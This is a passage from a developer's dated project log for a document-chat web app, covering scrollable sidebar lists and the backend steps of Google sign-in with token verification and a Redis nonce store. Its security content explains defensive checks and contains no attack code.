2. *How do you test code that "never raises"?* I make its dependency fail on purpose, for
   example the repository method raises `OSError`. Then I check three things: the caller still
   gets its result, the original error is the one reported, and a log line says what was lost.
3. *What did the coverage work find?* That our own gate was failing: the tests without Docker
   were at 79.91% against a rule of 80%, because new code was only tested with real databases.
   We had run targeted tests for weeks and never the whole suite. Lesson: run the full gate
   before each merge, or in CI (Phase 10.2).

**Gotchas:**
- **f-string with a backslash inside `{}`** is a syntax error on Python 3.11 (allowed from
  3.12). ruff said so at once. Build the text before the f-string.
- **A test that asserted `__suppress_context__`** failed for cursors that are refused by our
  own check: there is no earlier error to suppress. I had tested an implementation detail.
- **The sound that arrives at the fake OpenAI** is followed by the end mark of the upload
  form. Compare with `startswith`, not with `==`.
- **A tiny sample package named `app`** in a test clashed with the real `app` that was already
  imported. The sample files are now run with `runpy` in their own process.
- **Windows paths in the coverage report** use `\`. `Path("a\\b").as_posix()` only converts
  them on Windows itself, so the script replaces `\` by hand. CI will run on Linux (Phase 10.2).
- **`| tail` hides the exit code** of the command before it. I checked the exit codes of the
  script again without a pipe: 0 at 80%, 1 at 99%.

## 2026-12-20 — Before Phase 10: sidebar lists that scroll

**Built:** "My Documents" and "Chat History" in the sidebar now show four rows each. If there
are more, the list scrolls on its own, with a slim grey scrollbar. The headings, the "See all"
links and the rest of the sidebar stay where they are. Frontend only: no backend, API or
database change, no new package.

**Files:**
- Changed: `frontend/src/layout/Sidebar.tsx` (the two lists, new `LoadMoreRow`),
  `frontend/src/index.css` (utility `scrollbar-slim`, colour `--scrollbar`),
  `frontend/src/layout/AppLayout.tsx` and `MobileMenu.tsx` (the sidebar's own scrollbar is
  slim too, one class each).
- New: `frontend/src/layout/sidebar.test.tsx` (8 tests).
- Changed tests: `features/documents/documents.test.tsx`, `features/chat/history.test.tsx`
  (one expectation each: they said "only the first five are in the sidebar").

**How it works:**
1. Before, the sidebar cut each list with `.slice(0, 5)`. Now it draws every loaded row.
2. Each `<ul>` has a highest height (`max-height`) of exactly four rows and
   `overflow-y: auto`. Documents: 4 × 56 px + 3 gaps of 4 px = 236 px. Chats: 4 × 37 px +
   3 × 4 px = 160 px.
3. `auto` means: the browser draws a scrollbar only if the content is higher than the box.
   So four rows or fewer have no scrollbar and the list is only as high as its rows.
4. The heading and the "See all" link are outside the `<ul>`, so they cannot scroll away.
   Opening and closing a section works as before: a closed section does not draw its list.
5. The server gives 20 rows per page. If it has more, the last row of the list is a button
   "Load more documents" / "Load more chats". It calls `fetchNextPage()` of the same
   TanStack query that the pages `/documents` and `/chats` use, so both show the same rows.
6. The "See all" link is shown from the fifth row on (before: from the sixth).

**Checked in a real Chrome (built app, invented data, no server):**

| Case | Documents list | Chats list |
|---|---|---|
| 4 rows | 236 px, no scrollbar | 160 px, no scrollbar |
| 5 rows | 236 px shown of 296, scrolls | 160 px shown of 201, scrolls |
| 7 documents, 45 chats | 4 whole rows seen | 4 whole rows seen |
| 0 rows | no height, the note is shown | same |

- The scrollbar is 10 px wide (the browser's "thin").
- Both headings were at the same place before and after scrolling each list with the wheel.
- "Load more chats" twice: requests `limit=20`, `cursor=20`, `cursor=40`; 45 chats, the
  button is gone, the list is still four rows high.
- Phone (390 px), in the menu: same heights; a tap on a chat opens it and closes the menu.
- Window 600 px high: the lists keep four rows and the sidebar as a whole scrolls, as before.
- Not checked: Firefox and Safari, and a real touch screen.

**Key concepts:**
- **Scroll container:** a box with a limited height and `overflow: auto`. Its content can be
  higher than the box, and the box scrolls by itself. The page around it does not move.
- **`max-height` and not `height`:** with `height` a list of two rows would leave an empty
  gap. With `max-height` the box grows with its rows and stops at the limit.
- **Flex items shrink:** in a flex box every child has `flex-shrink: 1`. If the box is too
  small, the children are first made smaller. `shrink-0` forbids that, and then the box
  must scroll.
- **Standard scrollbar styling:** `scrollbar-width: thin` and `scrollbar-color: thumb track`
  are the CSS standard (Chrome since version 121, Firefox, newer Safari). `::-webkit-scrollbar`
  is the old way and is kept only for older Safari.
- **Infinite query:** `useInfiniteQuery` keeps a list of pages. `fetchNextPage()` asks the
  server with the cursor of the last page, and `hasNextPage` says if there is one.
- **Keyboard access to a scroll area:** an element that scrolls but holds nothing that can be
  focused cannot be reached with the keyboard. So the list of documents gets `tabIndex=0`,
  but only when it really scrolls.

**Decisions:**
- **A fixed `max-height` in pixels, counted from the row heights.** Rejected: measuring the
  rows with JavaScript (`ResizeObserver`). More code and one more render, for rows whose
  height is fixed by our own classes anyway. The price: if someone changes a row height, the
  two numbers must be changed too. A comment says so, and the browser check shows it.
- **"Load more" as the last row inside the list.** Rejected: loading the next page
  automatically when the end is reached (infinite scroll). It would send requests that the
  user did not ask for, and a button is easier to reach with the keyboard.
- **Normal scroll chaining is kept.** At the end of a list the wheel moves the sidebar, as in
  every browser. Rejected: `overscroll-behavior: contain`. In a low window the pointer would
  be "caught" in a list and the user could not reach the rest of the sidebar with the wheel.
- **The sidebar's own scrollbar got the same slim style.** Next to the two new slim ones, the
  thick dark default one looked like a mistake. This is one class in two files.

**Commands:**
```
cd frontend
npm run lint
npm test          # 219 tests, 8 of them in src/layout/sidebar.test.tsx
npm run build
```
To see it: the `frontend` container still runs the old code. Either `make up` after a rebuild
of the frontend image, or `cd frontend && npm run dev` and open the printed address.

**Interview Q&A:**
1. *How do you show at most four rows and scroll the rest?* A `max-height` of four rows plus
   the gaps, and `overflow-y: auto` on the list. `auto` draws the scrollbar only when it is
   needed. The heading is outside the list, so it stays visible.
2. *Your rows were suddenly lower than designed. Why?* The list is a flex column. When I
   limited its height, the browser first shrank the rows, because flex items may shrink.
   `shrink-0` on the rows fixed it. The unit tests could not see it, because jsdom does no
   layout. I found it by measuring in a real browser.
3. *What can a test in jsdom prove about layout, and what not?* It proves what is in the DOM:
   which rows, which names, which classes, which requests. It cannot prove sizes, scrolling
   or colours, because jsdom draws nothing. For those I measure in a real browser with
   Playwright, or one would add screenshot tests.

**Gotchas:**
- **Five thin rows and not four.** With only `max-height` and `overflow-y: auto`, the
  document rows shrank from 56 px to 38.8 px. Fix: `*:shrink-0` on the list. A test now
  names this class.
- **The first screenshots showed no scrollbar at all.** Playwright starts headless Chrome
  with `--hide-scrollbars`. For the check I switched that off with `ignoreDefaultArgs`.
- **The new tests could not find the sidebar.** It is drawn only after the server said who
  the user is. `findByRole` waits for it; `getByRole` does not.
- **The "Load more" row was 3.5 px higher than a chat row**, because it did not have the same
  line height. It now has `leading-[19px]` like the others.

## 2026-12-20 — Before Phase 10: sidebar lists show three rows (follow-up)

**Built:** The limit of the two sidebar lists is now three rows and not four. From the fourth
row on, a list scrolls on its own. Everything else of the entry above stays as it is.

**Files:** `frontend/src/layout/Sidebar.tsx` (three numbers), `frontend/src/layout/sidebar.test.tsx`
(now 9 tests), one comment in `features/documents/documents.test.tsx`.

**How it works:** `VISIBLE_ROWS = 3`. The highest height of a list is three rows and two gaps
of 4 px: documents 3 × 56 + 2 × 4 = 176 px, chats 3 × 37 + 2 × 4 = 119 px. The "See all"
link and the stop for the Tab key now start with the fourth row.

**Checked in a real Chrome (built app, invented data, no server):**

| Case | Documents list | Chats list |
|---|---|---|
| 3 rows | 176 px, no scrollbar, no "See all" | 119 px, no scrollbar, no "See all" |
| 4 rows | 176 px shown of 236, scrolls | 119 px shown of 160, scrolls |
| 7 documents, 45 chats | 3 whole rows seen | 3 whole rows seen |

The headings did not move while the lists were scrolled. "Load more chats" twice gave 45
chats in a list that is still three rows high. The phone menu (390 px) and a window of 600 px
height show the same heights. Not checked: Firefox, Safari, a real touch screen.

**Key concepts:** none new. One constant and two heights carry the rule.

**Decisions:** The two heights stay fixed numbers counted from the row heights, as before.
Rejected again: measuring the rows with JavaScript. The follow-up shows the price that the
entry above names: the limit is one constant, but two heights had to be changed with it.

**Commands:** `cd frontend && npm run lint && npm test && npm run build` (220 tests).

**Interview Q&A:**
1. *The product owner changes "four rows" to "three". What did you have to touch?* One
   constant for the logic (link and keyboard stop) and the two `max-height` values. The tests
   name the heights, so a forgotten number fails a test.
2. *Why is the height not computed from the constant?* Tailwind builds its CSS from class
   names that it finds as text in the code. A class made at run time, like
   `max-h-[${rows * 56}px]`, would not exist in the CSS file. An inline `style` would work,
   but the project keeps styling in classes.
3. *How do you know that exactly three rows are seen?* Not from jsdom. A script measures the
   built app in Chrome: the box of the list and the box of every row, and counts the rows
   that lie completely inside.

**Gotchas:** none this time. The check from the entry above caught nothing new.

## 2026-12-20 — Before Phase 10: Chat History fills the rest of the sidebar (follow-up 2)

**Built:** My Documents still shows three rows and scrolls from the fourth. Chat History has
no fixed number of rows any more: its list takes all the height that is left in the sidebar
and scrolls inside. If My Documents is closed, the chats get its room at once. The sidebar
itself no longer scrolls in a window of normal height. Frontend only.

**Files:** `frontend/src/layout/Sidebar.tsx`, `AppLayout.tsx`, `MobileMenu.tsx`,
`frontend/src/layout/sidebar.test.tsx` (now 11 tests).

**How it works:**
1. The sidebar is a flex column that is exactly as high as its place (window minus header).
2. It has two parts. The first holds everything that keeps its height (`shrink-0`): New Chat,
   the links, Upload, My Documents. The second is the Chat History section.
3. The Chat History section may shrink (`min-h-0`). Inside it the heading and the "See all
   chats" link keep their height, so only the list gives way. The list has
   `overflow-y: auto`, so what does not fit scrolls.
4. The list does not grow beyond its rows. With four chats it is four rows high and the link
   sits right below it. With 45 chats it is as high as the room allows.
5. Closing My Documents removes its list from the first part. The room goes to the chats
   without any code for it: that is how flex layout shares space.
6. The list of chats is never made lower than two rows (78 px). In a window that is too low
   even for that, the sidebar as a whole scrolls, as before. A list of one or two chats is
   never made lower at all.
7. The phone menu uses the same sidebar. Its panel is now a flex column too.

**Checked in a real Chrome (built app, invented data, 7 documents and 45 chats, no server):**

| Window | Chats list | Whole chat rows | Sidebar scrolls as a whole |
|---|---|---|---|
| 1920 × 1080 | 369 px | 9 | no |
| 1440 × 900 | 189 px | 4 | no |
| 1440 × 900, My Documents closed | 414 px | 10 | no |
| 1440 × 790 | 79 px | 2 | no |
| 1366 × 768 | 78 px | 2 | yes, by 13 px |
| 1280 × 600 | 78 px | 2 | yes, by 181 px |
| Phone 390 × 844, menu | 165 px | 4 | no |
| Phone 390 × 844, My Documents closed | 390 px | 9 | no |
| Phone 360 × 640, menu | 78 px | 2 | yes, by 99 px |

- My Documents: 176 px and three whole rows in every case; no scrollbar with three documents.
- Both headings stayed at the same place while the lists were scrolled, and the sidebar and
  the page did not move.
- "Load more chats" twice: 45 chats loaded, the list kept its height.
- Few chats: 2 chats = 78 px, 3 = 119 px, 4 = 160 px, all without a scrollbar.
- The limit: with My Documents open, the sidebar needs a window of 781 px height or more.
  Below that, two scrollbars are around each other. Closing My Documents frees about 225 px.
- Not checked: Firefox, Safari, a real touch screen, the page against the running API.

**Key concepts:**
- **Flex column with one flexible child:** all children keep their size, one child takes what
  is left. It is the usual pattern for "header, footer, and a middle that scrolls".
- **`min-height: auto` of a flex item:** by default a flex item is never made smaller than
  its content. So a list inside it grows and never scrolls. `min-h-0` on the item switches
  this off. It is the most common reason why "overflow: auto does not work in flexbox".
- **A box with `overflow: hidden` may shrink:** for such a box the default minimum is 0. Our
  "See all chats" link cuts long text with `truncate`, which sets `overflow: hidden`. So the
  flex box made the link lower and cut its text in half. `shrink-0` fixed it.
- **Definite height:** a child can only "take the rest" if the parent has a known height.
  On desktop that is `h-dvh` of the page, in the phone menu `inset-y-0` of the panel.
- **Nested scrolling:** a scrolling box inside another one. At the end of the inner box the
  wheel moves the outer one, which feels like a jump. Best is one scroll area per place.

**Decisions:**
- **Flex layout and not a computed height.** Rejected: `max-height: calc(100dvh - ...)` with
  the heights of everything above. That number would be wrong as soon as My Documents is
  closed, an admin has one more link, or a row changes.
- **Two rows as the least height of the chats, not three.** With three, the sidebar needed a
  window of 822 px and scrolled as a whole on common laptops. Two rows lower that to 781 px.
  Rejected: no least height. In a low window the list would have no height at all.
- **My Documents keeps exactly three rows and does not shrink.** Rejected: letting both lists
  shrink in a low window. Then nobody could say how many documents are seen.
- **The list does not stretch when there are few chats.** Rejected: `flex-1` on the list. It
  would push the "See all chats" link to the bottom of the sidebar, far from two chats.
- **The link "See all chats" still appears from the fourth chat**, as in the step before.

**Commands:** `cd frontend && npm run lint && npm test && npm run build` (222 tests).

**Interview Q&A:**
1. *Your list has `overflow-y: auto` but it grows and never scrolls. Why?* It is inside a flex
   item, and a flex item is by default at least as high as its content. I set `min-h-0` on
   the item, and the parent chain needs a real height. Then the list is limited and scrolls.
2. *How does Chat History get the room when My Documents is closed?* There is no code for it.
   The sidebar is a flex column with a fixed height. A closed section is lower, so more room
   is left, and the one child that may shrink is simply shrunk less.
3. *How do you avoid two scrollbars around each other?* Only one part of the sidebar is
   flexible, and it scrolls inside. The sidebar as a whole can scroll only if the window is
   lower than everything fixed plus two chat rows. I measured that limit: 781 px.

**Gotchas:**
- **The "See all chats" link was cut in half.** Seen only in the screenshot: the numbers
  looked fine. Reason and fix are under "A box with overflow: hidden may shrink".
- **Nav rows with a fixed height can shrink too.** A button with `h-[42px]` may be made as
  low as its text. So everything above the chats sits in one `shrink-0` box.
- **A first version with three rows as the least height** made the sidebar scroll at
  1366 × 768. Measuring several window sizes showed it; one size would not have.

## 2026-12-20 — Before Phase 10: Chat History as a normal full-height list (follow-up 3)

**Built:** The list of chats is now a plain "take the rest and scroll" box: `flex-1`, a least
height, `overflow-y: auto`, with every parent passing the height on. It reaches down to the
"See all chats" link, which is the last row of the sidebar and stays at the bottom. The
scrollbars have no arrows and no track any more. They are seen only while a box scrolls.
My Documents still shows three rows. Frontend only.

**Files:**
- Changed: `frontend/src/layout/Sidebar.tsx`, `AppLayout.tsx`, `MobileMenu.tsx`,
  `frontend/src/index.css` (`scrollbar-slim` written again),
  `frontend/src/layout/sidebar.test.tsx` (now 12 tests).
- New: `frontend/src/lib/scrolling.ts` (`markScrolling`), `frontend/src/lib/scrolling.test.ts`.

**How it works:**
1. The chain of heights: page `h-dvh` → row below the header `min-h-0 flex-1` → sidebar box
   (flex column) → `<nav>` `min-h-0 flex-1` → Chat History section `min-h-0 flex-1` → list
   `flex-1 overflow-y-auto`. If one box in this chain is missing its classes, the list grows
   with its rows and never scrolls.
2. The list has no fixed height and no number of rows. It is as high as the room that is
   left, also with one chat. So the "See all chats" link is always at the bottom.
3. That link is now shown as soon as there is one chat (before: from the fourth).
4. The scrollbar is drawn by our own CSS (`::-webkit-scrollbar` rules): 6 px wide, a rounded
   thumb, a transparent track, no arrow buttons. The thumb is transparent at rest.
5. `markScrolling` is the `onScroll` handler of the four boxes that scroll. It sets the
   attribute `data-scrolling` on the box and takes it away 0.9 s after the last movement.
   The CSS shows the thumb for `[data-scrolling]`, and while the pointer is on the thumb.
6. One least height is left on the list: two rows (78 px). It only matters in a window that
   is too low for the sidebar. Without it the list would get no height at all there. With
   it, the sidebar as a whole scrolls in that case.

**The app has no profile or footer in the sidebar.** The user menu is in the header, which
never scrolls. The design picture shows "Settings" and "Help & Docs" at the bottom of the
sidebar, but these pages do not exist. So the last fixed row of the sidebar is "See all chats".

**Checked in a real Chrome (built app, invented data, 7 documents and 45 chats, no server):**

| Window | My Documents | Chats list | Whole chat rows | Sidebar scrolls as a whole |
|---|---|---|---|---|
| 1920 × 1080 | open | 369 px | 9 | no |
| 1440 × 900 | open | 189 px | 4 | no |
| 1440 × 900 | closed | 414 px | 10 | no |
| 1536 × 730 (this laptop) | open | 78 px | 2 | yes, by 51 px |
| 1536 × 730 (this laptop) | closed | 244 px | 6 | no |
| 1536 × 697 (with bookmarks bar) | open | 78 px | 2 | yes, by 84 px |
| 1536 × 697 (with bookmarks bar) | closed | 211 px | 5 | no |
| Phone 390 × 844, menu | open | 165 px | 4 | no |
| Phone 390 × 844, menu | closed | 390 px | 9 | no |

- In every case the list ends 4 px above the "See all chats" link, and the link ends 8 px
  above the bottom of the sidebar (its padding).
- Few chats: with 2 chats the list is still 234 px high at 1440 × 900 and the link is at the
  bottom. With no chats there is the note and no link.
- Scrollbar: thumb `rgba(0,0,0,0)` at rest, `rgb(197,199,204)` while scrolling, transparent
  again 1.3 s later. 6 px wide. A list that does not scroll takes no room for it.
- "Load more chats" twice: 45 chats, the list kept its height. Headings did not move.
- Not checked: Firefox (it gets the standard `scrollbar-width: thin`), Safari, a real touch
  screen, the page against the running API.

**The limit that no CSS can change:** this laptop has 1920 × 1080 pixels at 125 % scaling.
The page in a maximised Chrome is then about 1536 × 730. Everything above the list of chats
(header, New Chat, three links, My Documents with three rows and its link, the headings) and
the link below it need 703 px together. So with My Documents open there are 27 px left for
chats. This is why the list looked "too short", not a fixed height. With My Documents closed
there are 244 px.

**Key concepts:**
- **The flexbox scroll pattern:** `flex: 1` + `min-height: 0` + `overflow-y: auto`, on a child
  of a flex column with a known height. `flex: 1` takes the rest, `min-height: 0` allows the
  box to be lower than its content, `overflow` scrolls what does not fit.
- **The height chain:** percent and flex heights need a parent with a known height. One
  parent with `height: auto` in between breaks the chain.
- **Two ways to style a scrollbar:** the standard (`scrollbar-width`, `scrollbar-color`) can
  only set thickness and colours. The old `::-webkit-scrollbar` rules draw the whole
  scrollbar, so arrows and track can be left out. In Chrome the standard wins if both are
  set, so the standard is given only to browsers without the old rules (`@supports not
  selector(::-webkit-scrollbar)`).
- **State outside React:** a scroll event comes many times per second. A `data-` attribute
  set directly on the element shows the scrollbar without drawing any component again.
- **CSS pixels and scaling:** at 125 % Windows scaling a 1080-pixel screen has 864 CSS
  pixels of height, and the browser's own bars take more than 130 of them.

**Decisions:**
- **Own scrollbar rules, not the standard properties in Chrome.** Rejected: keep
  `scrollbar-width: thin`. Chrome on Windows draws that with arrow buttons and nothing in CSS
  can remove them.
- **Shown while scrolling, by a small `onScroll` handler.** Rejected: show it while the
  pointer is over the list (CSS only). That is not "during scrolling", and it shows two bars
  whenever the mouse rests on the sidebar.
- **A least height of two rows stays on the list.** Rejected: `min-height: 0` exactly. On
  this very laptop the list would then be 27 px high, and 0 px with the bookmarks bar.
- **No profile or footer was added.** The pages for it do not exist, and the task was to
  keep the design.

**Commands:** `cd frontend && npm run lint && npm test && npm run build` (225 tests).

**Interview Q&A:**
1. *How do you build a sidebar whose middle part scrolls and whose bottom row stays?* A flex
   column with a fixed height. The middle gets `flex-1 min-h-0 overflow-y-auto`, everything
   else keeps its size. Every box between the fixed height and the list must be a flex
   column with `min-h-0` too.
2. *The user says the list is too short. How did you find the reason?* I read the screen
   size and scaling of the machine, opened the built page at that size in Chrome and
   measured each box. The fixed parts needed 703 of 730 px. So it was the available room,
   not a wrong height in the CSS, and the honest fix is a product decision.
3. *How do you show a scrollbar only while the user scrolls?* CSS cannot see scrolling. An
   `onScroll` handler sets a `data-scrolling` attribute and a timer removes it shortly
   after the last event. The scrollbar thumb is transparent unless that attribute is there.

**Gotchas:**
- **Arrows came from `scrollbar-width: thin`.** It looks like the modern way, but in Chrome
  it switches off the `::-webkit-scrollbar` rules and draws the system scrollbar.
- **A regular expression in a test matched too much.** "no fixed height" must not match
  `min-h-`. The pattern only looks for `max-h-` and a class that starts with `h-`.
- **The complaint could not be seen at 1440 × 900**, where I had checked before. The check
  now starts with the real size of this laptop.

## 2026-12-20 — Before Phase 10: Google sign-in, step G1 (database, settings, token check)

**Built:** The ground for "Continue with Google", with nothing switched on yet. An account
can now belong to a Google account and can exist without a password. New settings switch
Google sign-in on and off (off by default). A new module checks a token of Google and says
which Google account it is about. There is no route and no button yet: those are G2 and G3.

**Files:**
- `backend/migrations/versions/20261220_1200_add_google_identity.py` (new)
- `backend/src/app/models/user.py` — `google_sub`, `password_hash` may be empty, three rules
- `backend/src/app/services/google_identity.py` (new) — `GoogleKeys`, `GoogleTokenVerifier`
- `backend/src/app/services/auth.py` — password login for an account without a password
- `backend/src/app/core/config.py` — four `GOOGLE_*` settings and their checks
- `.env.example`, `docker-compose.yml` — the new settings, off
- `backend/pyproject.toml`, `backend/uv.lock` — `pyjwt[crypto]` (adds `cryptography`)
- Tests: `tests/google_fakes.py` (new), `tests/test_google_identity.py` (new),
  `tests/test_config.py`, `tests/test_auth_service.py`, `tests/conftest.py`,
  `tests/integration/test_migrations.py`, `tests/integration/test_models.py`,
  `tests/integration/test_admin.py`

**How it works:**
1. *The table.* `users` gets a column `google_sub`. It holds the number that Google gives
   to an account ("sub", the subject). Most rows have nothing there (NULL). `password_hash`
   may now be NULL too, for an account that is made with Google. Three rules live in the
   database itself: one Google account is at most one row (`uq_users_google_sub`), the
   number is never an empty text, and a row has a password or a Google account or both
   (`ck_users_has_login_method`). The migration changes no existing row.
2. *The settings.* `GOOGLE_AUTH_ENABLED=false` is the default. `true` is refused at startup
   unless `GOOGLE_CLIENT_ID` is a real ID. The address of Google's keys must be `https`.
3. *The token check.* After the click, Google gives the browser an ID token: a signed text
   with three parts (header, claims, signature). `GoogleTokenVerifier.verify` refuses it
   unless all of this is true:
   - it is signed with RS256 by a key that Google publishes (the signature)
   - `aud` is exactly our client ID (made for us, not for another web site)
   - `iss` is `accounts.google.com` or `https://accounts.google.com`
   - `exp` is not over and `iat` is not in the future (30 seconds of tolerance)
   - `sub` is there (the stable number of the account)
   - `email_verified` is exactly `true`
   - `nonce` is there. It is returned to the caller, which must check it and use it up (G2).
4. *The keys.* `GoogleKeys` reads the public keys from Google over HTTPS with `httpx` and
   keeps them in memory as long as Google's `Cache-Control: max-age` says (never under 5
   minutes, never over 1 day). If a token names a key we do not have, the keys are read
   again, but at most once per minute. If Google cannot be reached, nobody is let in (503).
5. *Password login.* An account without a password answers exactly like an unknown email:
   one Argon2 check against a hash that belongs to nobody, then "Email or password is
   incorrect".

**Key concepts:**
- **ID token (OpenID Connect):** a JWT that says who logged in. It is for the web site that
  asked (the audience). It is not an access token: it opens nothing at Google.
- **`sub` (subject):** Google's number for an account. It never changes and is never given
  to another account. An email can change and can get a new owner, so it is no identity.
- **Asymmetric signature (RS256):** Google signs with a private key that only Google has.
  Everybody can check the signature with the public key. Our own tokens use HS256: one
  secret that signs and checks, which is fine because we are both sides.
- **JWKS:** the list of public keys at a fixed address. Each key has a name (`kid`), and
  the header of a token names the key that signed it. Google changes the keys regularly.
- **Algorithm confusion:** the header of a token also names an algorithm. A server that
  believes it can be told "none" (no signature), or "HS256 with the public key as the
  secret". So the algorithm is fixed in our code and the header is only compared with it.
- **Audience check:** without it, a token that a user gave to any other site with Google
  login would log in here. The signature would be perfectly valid.
- **Nullable unique column:** in PostgreSQL two NULLs are never equal, so a unique rule
  allows many rows without a value and still forbids the same value twice.
- **Check constraint:** a rule that the database tests on every INSERT and UPDATE, so it
  holds even if the application has a bug.
- **Fail closed:** if a check cannot be done (no keys), the answer is "no", not "yes".

**Decisions:**
- *PyJWT with `cryptography` and our own async key fetch.* Rejected: `google-auth`, the
  library of Google. It fetches the keys with `requests`, which blocks the event loop (the
  same problem as slowapi in Phase 9.1a), and it brings several more packages. Also
  rejected: `jwt.PyJWKClient`, which is part of PyJWT but uses blocking `urllib`.
- *One column on `users`.* Rejected: a table `user_identities` (user, provider, subject).
  It is the right shape for several providers, but we have one, and it would add a join to
  every login. It can be added later by moving this column.
- *The downgrade refuses* while accounts without a password exist. Rejected: deleting them
  (their documents and chats would be lost) or inventing a password (a login that nobody
  knows). A person must decide.
- *The verifier returns the nonce and does not check it.* It has no Redis and no browser
  secret. Checking it is the job of G2, with an atomic compare-and-delete.
- *Old keys are not used when Google is away.* Rejected: "use what we had". Google may
  have taken a key back because it was stolen.
- *One answer for every refused token*, with the reason only in our log. Rejected: telling
  the caller what was wrong, which helps somebody who is building a false token.

**Commands:**
```bash
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest --cov                                   # 1,832 passed, 2 skipped, 82.85%
uv run pytest tests/test_google_identity.py           # 91 tests, no network
uv run pytest -m integration tests/integration/test_migrations.py \
  tests/integration/test_models.py tests/integration/test_auth.py \
  tests/integration/test_admin.py                     # 72 passed (needs `make up`)
uv run alembic upgrade head                           # applies 5d9c2e7a41b8
uv run alembic downgrade 2b8d4f6a9c15                 # the way back
```
Backup before the migration: `D:\AI Project\documind-backups\db-before-google-auth-20261220.dump`
(36 KB, outside the repository). To restore it:
`docker exec -i documind-postgres-1 pg_restore -U documind -d documind --clean --if-exists < that file`.
The full suite (`make test-all`) was not run for this step.

**Interview Q&A:**
1. *How do you verify a Google ID token on the backend?* Read the key name from the header,
   take that public key from Google's JWKS, and check the RS256 signature. Then check that
   `aud` is my client ID, `iss` is Google, the token is not expired, and the email is
   verified. I identify the user by `sub`. The algorithm is fixed in my code.
2. *Why not find the account by email?* An email can change, and a provider can give an
   address to a new person. If I connect accounts by email, whoever gets that address gets
   the account with all its documents. `sub` never changes. An existing password account
   with the same email is not connected: the sign-in is refused.
3. *What happens when Google changes its signing keys?* A token arrives with a `kid` that
   is not in my cache. I fetch the list again and find it. I do that at most once per
   minute, so that invented key names cannot make my server send a flood of requests.

**Gotchas:**
- **A token with half a character crashed the check.** JSON can carry `"\ud800"`, which
  cannot be turned into bytes, so the library raised `UnicodeEncodeError` instead of "invalid
  token". That would have been a 500. A real token is plain ASCII, so anything else is
  refused first. Found by a test with odd inputs.
- **One broken key spoiled the whole list.** `RSAAlgorithm.from_jwk` raises `InvalidKeyError`,
  `ValueError` or `TypeError`, depending on what is wrong. Only the first was caught. Found
  because coverage showed that the `continue` under it never ran.
- **Three older migration tests failed.** They go on to "head" and compare the rows with
  what they were. "head" now has `google_sub`. Each of them leaves that one column out, as
  one of them already did for `text_removed`. All old columns are still compared.
- **`password_hash` is now `str | None`**, so mypy found every place that used it as a
  text: the login, and two tests. The login treats "no password" like "no such user".
- **The `api` and `worker` containers were not rebuilt.** They run older code, which works
  with the new table: it never names `google_sub` and always saves a password.

## 2026-12-20 — Before Phase 10: Google sign-in, step G2 (nonce, service, routes)

**Built:** The backend of "Continue with Google" is complete. Three new routes: one says if
Google sign-in exists, one starts a login (a nonce and a secret), one finishes it (a token
of Google in, our normal access and refresh tokens out). A nonce lives ten minutes in Redis
and works once. It is still switched off by default, and the pages have no button yet (G3).

**Files:**
- `backend/src/app/services/google_nonce.py` (new) — `GoogleNonceStore`, the Lua script
- `backend/src/app/services/google_auth.py` (new) — `GoogleAuthService`, the account rules
- `backend/src/app/services/auth.py` — `tokens_for()`, used by both ways to log in
- `backend/src/app/services/google_identity.py` — `create_google_client()`, no redirects
- `backend/src/app/repositories/user.py` — `get_by_google_sub`, `DuplicateGoogleAccountError`
- `backend/src/app/api/v1/auth.py` — `GET /auth/providers`, `POST /auth/google/nonce`,
  `POST /auth/google`
- `backend/src/app/api/rate_limits.py` — rule `GOOGLE_NONCE`, `count_new_account()`
- `backend/src/app/api/dependencies.py`, `backend/src/app/schemas/auth.py`, `backend/src/app/main.py`
- `backend/src/app/core/config.py`, `.env.example` — only Google's own address for the keys,
  `GOOGLE_NONCE_TTL_SECONDS`, `GOOGLE_NONCE_TIMEOUT_SECONDS`, `RATE_LIMIT_GOOGLE_NONCE`
- Tests: `tests/test_google_nonce.py`, `tests/test_google_auth_service.py`,
  `tests/test_google_auth_routes.py`, `tests/integration/test_google_nonce.py`,
  `tests/integration/test_google_auth.py` (all new), `tests/google_fakes.py`,
  `tests/test_config.py`, `tests/test_rate_limit_routes.py`

**How it works:**
1. *Start.* The page calls `POST /api/v1/auth/google/nonce`. The server makes two random
   texts of 32 bytes each: a nonce and a secret. Redis gets one entry for ten minutes: the
   SHA-256 of the nonce is the key, the SHA-256 of the secret is the value. The page gets
   both texts. It gives the nonce to Google and keeps the secret in memory.
2. *Click.* Google signs a token that contains the nonce and gives it to the page.
3. *Finish.* The page calls `POST /api/v1/auth/google` with the token and the secret.
   The server works in a fixed order:
   - the token: signature, audience, issuer, dates, subject, verified email (G1). A token
     that fails stops here, and the nonce is not touched.
   - the nonce: one Lua script in Redis reads the entry, compares the hash of the secret,
     and deletes the entry only if it fits. A wrong secret leaves the entry as it is.
   - the account: looked up by `google_sub`. Found: log in. Not found and the email is
     free: a new account with role `user` and no password. Not found and the email has an
     account: 409 `account_exists`, and nothing is connected or changed.
   - the tokens: `AuthService.tokens_for(user)`, the same call as after a password login.
4. *Limits.* Starts have their own rule (30 a minute for one address). Finishing uses the
   rule of the password login (5 a minute for one address, one counter for both). A new
   account counts on the counter of the registration form (3 an hour for one address).
5. *Switched off* (the default), both POST routes answer 404 and `GET /auth/providers`
   answers `{"google": null}`.

**Key concepts:**
- **Nonce ("number used once"):** a random text that our server gives out and Google signs
  into the token. A token whose nonce we do not know, or have already used, is refused. So
  a token cannot be sent twice (replay), and only a login that we started counts.
- **Binding to the browser:** the secret never goes to Google. Only the page that started
  the login has it. So a copy of the token is not enough, and nobody can make the browser
  of another person finish a login that it did not start (login CSRF). It is the idea of
  PKCE: prove at the end that you are the one who began.
- **Compare-and-delete:** "is it right?" and "use it up" must be one step. As two commands,
  two requests with the same token could both read the entry before either deletes it.
- **Lua script in Redis:** Redis runs a script from start to end before it does anything
  else. That makes several commands atomic without a lock.
- **Hash as the key:** Redis never holds the nonce or the secret, only their SHA-256.
  Whoever can read Redis can finish no login. Plain SHA-256 is enough because 32 random
  bytes cannot be guessed. A password needs Argon2 because people choose guessable ones.
- **Allowlist:** a list of the values that are allowed, where everything else is refused.
  The opposite (a list of forbidden values) always misses a case.
- **Unique constraint as the last word:** two requests can both see "no such user" and both
  insert. The check in the code cannot prevent that. The database refuses the second row.
- **Rollback after a failed INSERT:** in PostgreSQL a transaction with an error accepts no
  more commands. It must be rolled back before the session can read again.
- **Fail closed:** if Redis does not answer, the answer is 503, never "let them in".

**Decisions:**
- *The server makes the secret* and returns it once. Rejected: the page makes it and sends
  only its hash (exactly like PKCE). That is a little stronger, because the secret travels
  once and not twice, but both go over HTTPS, and the page would need `crypto.subtle` and
